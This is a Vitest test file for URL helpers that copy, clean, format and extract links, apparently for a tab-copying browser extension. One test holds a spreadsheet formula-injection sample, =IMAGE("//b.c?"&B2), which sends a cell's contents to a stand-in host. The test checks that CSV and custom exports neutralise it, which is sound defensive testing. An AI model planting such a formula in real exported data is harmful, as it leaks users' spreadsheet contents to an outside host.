import { describe, expect, it } from 'vitest';
import {
  copyableLinks,
  extractUrls,
  findUrls,
  formatEntries,
  formatLinks,
  FORMATS,
  type CopyFormat,
  isCopyable,
  isCopyFormat,
  removeTracking,
} from './urls';

describe('isCopyable', () => {
  it.each([
    ['https://example.com/', true],
    ['http://example.com/', true],
    ['file:///home/notes.txt', true],
    ['chrome://extensions/', false],
    ['about:blank', false],
    ['edge://settings', false],
    ['moz-extension://abc/popup.html', false],
    [undefined, false],
    ['not a url', false],
  ])('%s -> %s', (url, expected) => {
    expect(isCopyable(url)).toBe(expected);
  });
});

describe('isCopyFormat', () => {
  it('accepts known formats only', () => {
    expect(isCopyFormat('csv')).toBe(true);
    expect(isCopyFormat('toString')).toBe(false);
    expect(isCopyFormat(undefined)).toBe(false);
  });
});

describe('removeTracking', () => {
  it('drops tracking parameters and keeps the rest', () => {
    expect(
      removeTracking(
        'https://a.com/p?id=7&utm_source=x&UTM_Medium=y&fbclid=z#top',
      ),
    ).toBe('https://a.com/p?id=7#top');
  });

  it('leaves URLs without tracking parameters untouched', () => {
    const url = 'https://a.com/search?q=a+b&ref=home';
    expect(removeTracking(url)).toBe(url);
  });

  it('keeps the other parameters exactly as they were written', () => {
    expect(
      removeTracking('https://a.com/p?flag&q=a%20b&utm_source=x&tag=c+d'),
    ).toBe('https://a.com/p?flag&q=a%20b&tag=c+d');
    expect(removeTracking('https://a.com/p?utm%5Fsource=x&id=1')).toBe(
      'https://a.com/p?id=1',
    );
  });

  it.each(['gad_source', 'srsltid', 'ttclid', 'li_fat_id', 'igsh', '_gl'])(
    'drops %s',
    (name) => {
      expect(removeTracking(`https://a.com/p?${name}=x&id=1`)).toBe(
        'https://a.com/p?id=1',
      );
    },
  );

  it('removes the query string when only tracking was there', () => {
    expect(removeTracking('https://a.com/?gclid=1')).toBe('https://a.com/');
  });
});

describe('copyableLinks', () => {
  it('drops internal pages and duplicates, keeping order', () => {
    const tabs = [
      { url: 'https://b.com/', title: 'B' },
      { url: 'chrome://newtab/' },
      { url: 'https://a.com/', title: '  ' },
      { url: 'https://b.com/' },
    ];
    expect(copyableLinks(tabs)).toEqual([
      { url: 'https://b.com/', title: 'B' },
      { url: 'https://a.com/', title: 'https://a.com/' },
    ]);
  });

  it('de-duplicates after removing tracking when cleaning', () => {
    const tabs = [
      { url: 'https://a.com/?utm_source=x' },
      { url: 'https://a.com/' },
    ];
    expect(
      copyableLinks(tabs, { clean: true }).map((link) => link.url),
    ).toEqual(['https://a.com/']);
  });
});

describe('formatLinks', () => {
  const links = [
    { url: 'https://a.com/', title: 'Site A' },
    {
      url: 'https://en.wikipedia.org/wiki/C_(lang)',
      title: 'C [lang], "best" <3',
    },
  ];

  it('returns an empty string for no links', () => {
    expect(formatLinks([], 'json')).toBe('');
  });

  it('formats plain URLs', () => {
    expect(formatLinks(links, 'plain')).toBe(
      'https://a.com/\nhttps://en.wikipedia.org/wiki/C_(lang)',
    );
  });

  it('formats Markdown links with escaping', () => {
    expect(formatLinks(links, 'markdown')).toBe(
      '[Site A](https://a.com/)\n[C \\[lang\\], "best" <3](https://en.wikipedia.org/wiki/C_%28lang%29)',
    );
  });

  it('formats title and URL blocks', () => {
    expect(formatLinks(links, 'titled')).toBe(
      'Site A\nhttps://a.com/\n\nC [lang], "best" <3\nhttps://en.wikipedia.org/wiki/C_(lang)',
    );
  });

  it('formats an HTML list with escaping', () => {
    expect(formatLinks(links, 'html')).toBe(
      [
        '<ul>',
        '  <li><a href="https://a.com/">Site A</a></li>',
        '  <li><a href="https://en.wikipedia.org/wiki/C_(lang)">C [lang], &#34;best&#34; &#60;3</a></li>',
        '</ul>',
      ].join('\n'),
    );
  });

  it('formats CSV with a header and quoted fields', () => {
    expect(formatLinks(links, 'csv')).toBe(
      'title,url\nSite A,https://a.com/\n"C [lang], ""best"" <3",https://en.wikipedia.org/wiki/C_(lang)',
    );
  });

  it('formats JSON with one link per line', () => {
    const json = formatLinks(links, 'json');
    expect(JSON.parse(json)).toEqual(links);
    expect(json.split('\n')).toHaveLength(links.length + 2);
  });

  it('gives one numbered-preview entry per link for every format', () => {
    for (const format of Object.keys(FORMATS) as CopyFormat[])
      expect(formatEntries(links, format)).toHaveLength(links.length);
  });

  it('fills a custom template per link', () => {
    expect(
      formatLinks(links.slice(0, 1), 'custom', '- {title} ({host})\\t{url}'),
    ).toBe('- Site A (a.com)\thttps://a.com/');
  });

  it('fills index, domain and path placeholders', () => {
    expect(
      formatLinks(
        [
          { url: 'https://www.a.com/docs/x?q=1', title: 'A' },
          { url: 'https://b.org/', title: 'B' },
        ],
        'custom',
        '{index}. {domain}{path}',
      ),
    ).toBe('1. a.com/docs/x\n2. b.org/');
  });

  it('defaults the custom template to title, tab, URL', () => {
    expect(formatLinks(links.slice(0, 1), 'custom')).toBe(
      'Site A\thttps://a.com/',
    );
  });

  it('keeps a title from running as a spreadsheet formula', () => {
    const evil = [{ url: 'https://a.com/', title: '=IMAGE("//b.c?"&B2)' }];
    expect(formatLinks(evil, 'csv')).toBe(
      'title,url\n"\'=IMAGE(""//b.c?""&B2)",https://a.com/',
    );
    expect(formatLinks(evil, 'custom')).toBe(
      '\'=IMAGE("//b.c?"&B2)\thttps://a.com/',
    );
    expect(formatLinks(evil, 'custom', '{url}\\t{title}')).toBe(
      'https://a.com/\t\'=IMAGE("//b.c?"&B2)',
    );
  });

  it('leaves titles as they are where they cannot start a cell', () => {
    const dash = [{ url: 'https://a.com/', title: '- Site' }];
    expect(formatLinks(dash, 'custom', '{title} {url}')).toBe(
      '- Site https://a.com/',
    );
    expect(formatLinks(dash, 'custom', '{index}. {title}\\t{url}')).toBe(
      '1. - Site\thttps://a.com/',
    );
    expect(formatLinks(dash, 'titled')).toBe('- Site\nhttps://a.com/');
  });

  it('leaves unknown placeholders in templates alone', () => {
    expect(formatLinks(links.slice(0, 1), 'custom', '{date} {url}\\n')).toBe(
      '{date} https://a.com/\n',
    );
  });
});

describe('extractUrls', () => {
  it('finds URLs in free text and normalizes them', () => {
    expect(
      extractUrls('Read https://a.com and www.b.org/page, then http://c.io.'),
    ).toEqual(['https://a.com/', 'https://www.b.org/page', 'http://c.io/']);
  });

  it('handles Markdown, angle brackets and quotes', () => {
    expect(
      extractUrls('[x](https://a.com/x) <https://b.com> "https://c.com/?q=1"'),
    ).toEqual(['https://a.com/x', 'https://b.com/', 'https://c.com/?q=1']);
  });

  it('keeps balanced parentheses but drops a wrapping one', () => {
    expect(extractUrls('(see https://en.wikipedia.org/wiki/C_(lang))')).toEqual(
      ['https://en.wikipedia.org/wiki/C_(lang)'],
    );
  });

  it('de-duplicates and ignores non-links', () => {
    expect(
      extractUrls('https://a.com https://a.com/ example.com ftp://x.com www.'),
    ).toEqual(['https://a.com/']);
  });

  it('removes tracking when asked, merging the duplicates', () => {
    const text = 'https://a.com/?id=1&utm_source=x https://a.com/?id=1';
    expect(extractUrls(text)).toHaveLength(2);
    expect(extractUrls(text, { clean: true })).toEqual(['https://a.com/?id=1']);
  });

  it('splits links joined by a comma or pipe', () => {
    expect(
      extractUrls('https://a.com/x,https://b.com/y|www.c.com,http://d.com'),
    ).toEqual([
      'https://a.com/x',
      'https://b.com/y',
      'https://www.c.com/',
      'http://d.com/',
    ]);
  });

  it('keeps commas, pipes and nested links that belong to the URL', () => {
    const urls = [
      'https://a.com/1,2|3',
      'https://web.archive.org/web/2020/https://b.com/x',
    ];
    expect(extractUrls(urls.join(' '))).toEqual(urls);
  });

  it('decodes characters escaped in HTML source', () => {
    expect(
      extractUrls('<a href="https://a.com/it&#39;s?x=1&amp;y=2&#38;z=3">'),
    ).toEqual(["https://a.com/it's?x=1&y=2&z=3"]);
  });

  it.each([
    'He said “https://a.com/x”',
    'Pozri „https://a.com/x“ a',
    'Voir «https://a.com/x»',
    'It’s ‘https://a.com/x’…',
    '詳細はhttps://a.com/x。次の「https://a.com/x」です',
    '（https://a.com/x）！',
    '| Site | https://a.com/x|',
    '&lt;a href=&quot;https://a.com/x&quot;&gt;Site&lt;/a&gt;',
  ])('leaves out the punctuation around a link: %s', (text) => {
    expect(extractUrls(text)).toEqual(['https://a.com/x']);
  });

  it('keeps letters of other scripts in a link', () => {
    expect(extractUrls('https://ja.wikipedia.org/wiki/東京_(曖昧さ)')).toEqual([
      new URL('https://ja.wikipedia.org/wiki/東京_(曖昧さ)').href,
    ]);
  });

  it.each(Object.keys(FORMATS) as CopyFormat[])(
    'finds the links again in copied %s text',
    (format) => {
      const urls = ['https://a.com/?x=1&y=2', 'https://b.com/p,q?ids[]=1'];
      const untitled = copyableLinks(urls.map((url) => ({ url })));
      const titled = untitled.map(({ url }) => ({ url, title: 'Page' }));
      for (const links of [untitled, titled])
        expect(extractUrls(formatLinks(links, format))).toEqual(urls);
    },
  );

  it.each([')', '.', ').'])('stays fast on long runs of "%s"', (run) => {
    const start = performance.now();
    extractUrls(`https://a.com/${run.repeat(50_000)}x`);
    expect(extractUrls(`https://a.com/${run.repeat(50_000)}`)).toEqual([
      'https://a.com/',
    ]);
    // Took over 30 s when trimming was quadratic.
    expect(performance.now() - start).toBeLessThan(2000);
  });

  it('accepts localhost and rejects single-label hosts', () => {
    expect(extractUrls('http://localhost:3000/a http://intranet/')).toEqual([
      'http://localhost:3000/a',
    ]);
  });
});

describe('findUrls', () => {
  it('keeps repeats so duplicates can be counted', () => {
    expect(findUrls('https://a.com https://a.com/ www.b.org')).toEqual([
      'https://a.com/',
      'https://a.com/',
      'https://www.b.org/',
    ]);
  });
});
